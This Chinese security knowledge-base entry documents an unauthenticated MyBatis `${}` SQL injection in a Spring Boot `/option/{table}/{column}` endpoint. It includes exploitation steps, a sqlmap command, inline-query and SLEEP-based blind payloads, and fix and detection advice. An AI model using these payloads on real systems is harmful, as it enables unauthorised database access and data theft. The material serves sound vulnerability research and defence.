---
id: web-generic-sqli-mybatis-option-table-column-pathvar-unauth
title: Spring Boot 字典接口 /option/{table}/{column} 免鉴权，MyBatis `SELECT ${column} FROM ${table}` 路径变量标识符注入
type: scenario
domain: web
path: web/generic/sqli
technique: mybatis-dollar-option-pathvar-identifier-sqli
tags:
- sqli
- java
- spring-boot
- mybatis
- identifier-injection
- unauthorized
- ignoreauth
- sqlmap
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1027
  verified_at: '2026-12-10T05:06:38+08:00'
  notes: 已对照原文与图14/16/17/18核对：mapper为SELECT distinct ${column} FROM ${table} where ${column} is not null and ${column} != 空串，Controller为/option/{tableName}/{columnName}加@IgnoreAuth，sqlmap实测URI inline query与MySQL>=5.6，均一致；已将column出现次数由四次修正为三次。原文未标注受影响版本，未设affected_versions；未复跑PoC
url: /docs/web/generic/sqli/web-generic-sqli-mybatis-option-table-column-pathvar-unauth/
draft: false
kb_aliases:
- MyBatis 美元符注入
- option/{tableName}/{columnName} 注入
- 字典表接口 SQL 注入
- PathVariable 标识符注入
- '@IgnoreAuth SQL 注入'
- sqlmap URI 注入点
---

## 一句话结论

Spring Boot 项目的 Mapper 里 `SELECT distinct ${column} FROM ${table} where ${column} is not null and ${column} != ''` 用 `${}` 文本替换拼表名/列名，Controller 的 `/option/{tableName}/{columnName}` 又把两个路径变量原样传入，且方法带 `@IgnoreAuth` 免 token；把 columnName 段换成子查询（如 `users/(SELECT CONCAT(...))`）即可未授权完成 inline query、报错与时间盲注，交给 sqlmap 直接打 URI 注入点。

## 原理

- **`${}` 是文本替换不是预编译**：MyBatis 的 `#{}` 会生成 `?` 占位符走 PreparedStatement；`${}` 在 SQL 组装阶段做字符串替换，且本例用在**标识符位置**（select 列、from 表名、where 列名），这类位置本来也无法参数化。`column` 在同一语句里出现三次（select 列与 where 两处），任一替换点都可注入。
- **入口与鉴权**：Controller 形如 `@RequestMapping("/option/{tableName}/{columnName}") @IgnoreAuth public R getOption(@PathVariable String tableName, @PathVariable String columnName, String level, String parent)`，把 table/column 放进 Map 交给 `commonService.getOption→commonDao.getOption`。拦截器对带 `@IgnoreAuth` 的方法直接放行，因此无需 Token。
- **注入形态**：请求路径第二段（columnName）可写任意 SQL 片段。sqlmap 将其识别为 URI inline query，例如 `/option/users/(SELECT CONCAT(...))`；也可用 `users/id AND (SELECT 8776 FROM (SELECT(SLEEP(5)))x)` 做时间盲注。由于语句模板是 `SELECT distinct <column> FROM <table> ...`，替换成括号子查询或带 AND 的条件表达式都能保持语法成立。
- **为什么成立**：把用户输入拼进 SQL 的标识符/语法位置，等价于直接拼接 SQL；黑名单/免鉴权注解都没有改变这一点。表名段 `users` 也是拼接点，但受 URL 路由匹配约束，通常以 column 段为主注入点。

## 触发条件

- Spring Boot + MyBatis 应用，Mapper XML 在 select/from/where 等位置使用 `${}` 接收请求参数。
- 对应 Controller 用 `@PathVariable`/`@RequestParam` 把参数原样传入 Mapper，无白名单/转义。
- 接口带 `@IgnoreAuth` 或位于拦截器白名单，未授权可达。
- 数据库为 MySQL（示例），支持子查询/时间函数；注入位置可通过 sqlmap 或手工布尔/时间判断。

## 利用步骤

1. 全局搜索 Mapper XML 中的 `${`，定位出现在 select/from/where/order by 的语句，逐层追到 Controller 与 URL 映射。
2. 找到 `/option/{tableName}/{columnName}` 一类字典/下拉接口，确认方法上的 `@IgnoreAuth` 与参数直传。
3. 构造正常请求确认基线：`GET /option/users/id` 返回用户 id 列表；在路径参数末尾加 `*` 标出注入点交给 sqlmap：`sqlmap -u "http://host/option/users/id*" --batch --dbs`。
4. 也可手工注入：column 段填 `(SELECT CONCAT(0x71,(SELECT database()),0x71))` 观察回显/报错；或 `id AND (SELECT 8776 FROM (SELECT(SLEEP(5)))x)` 看时延。
5. 按 sqlmap 结果枚举库表列并取数据（原文在 users 表 id 列位置完成验证）。

## PoC

```http
GET /yiyaoguanlixitong/option/users/id* HTTP/1.1
Host: 192.168.242.1:8081
Accept: application/json, text/plain, */*
```

```text
# sqlmap 识别到的 URI 注入（inline query）
/option/users/(SELECT CONCAT(CONCAT(0x71716a7071,(CASE WHEN (88=8820) THEN 0x31 ELSE 0x30 END)),0x717a6b6b71))

# 时间盲注形态
/option/users/id AND (SELECT 8776 FROM (SELECT(SLEEP(5)))tnDu)
```

说明：原文用 sqlmap 对 `id*` 位置完成验证并记录数据；表名段同样是 `${table}` 拼接点，可按路由约束尝试。未在本机复跑。

## 变体与关联

- 同类标识符注入的通用原理与表名/ORDER BY 位置见 [[web-generic-sqli-java-identifier-table-order-by-injection]]；MyBatis `${columnKey} ${order}` 排序注入实例见 [[web-generic-sqli-hanvon-eface-order-columnkey-mybatis]]。
- 变体：`${}` 出现在 `order by`、`group by`、`limit`、表名等位置时，分别用 `(case when ...)`、子查询、`procedure analyse()` 等构造；有回显时优先 UNION/报错，无回显用时间或布尔。
- 关联：`@IgnoreAuth` 类免鉴权接口的发现与滥用见 [[web-generic-auth-ignoreauth-resetpass-username-hardcoded-password]]；同类 MyBatis like 注入见 [[web-generic-sqli-docsys-getuserlist-mybatis-like]]。
- 边界：Mapper 改用 `#{}`/白名单校验标识符、接口要求有效 Token、参数被类型强转或正则白名单限制时失效。

## 检测与防御

- **修复**：标识符位置禁止 `${}` 拼接用户输入；对表名/列名使用代码内枚举白名单映射（如 `Map<String,String> allowedColumns`），SQL 中只使用白名单常量。
- **加固**：敏感/字典接口不要标 `@IgnoreAuth`，或仅允许内部调用；数据库账号最小权限。
- **检测**：请求路径中出现 `(`、`SELECT`、`SLEEP`、`CONCAT`、`AND` 等 SQL 片段；同一接口被 sqlmap 类工具高频探测（大量 500/时间阶梯响应）；审计日志中 `/option/` 路径参数异常。
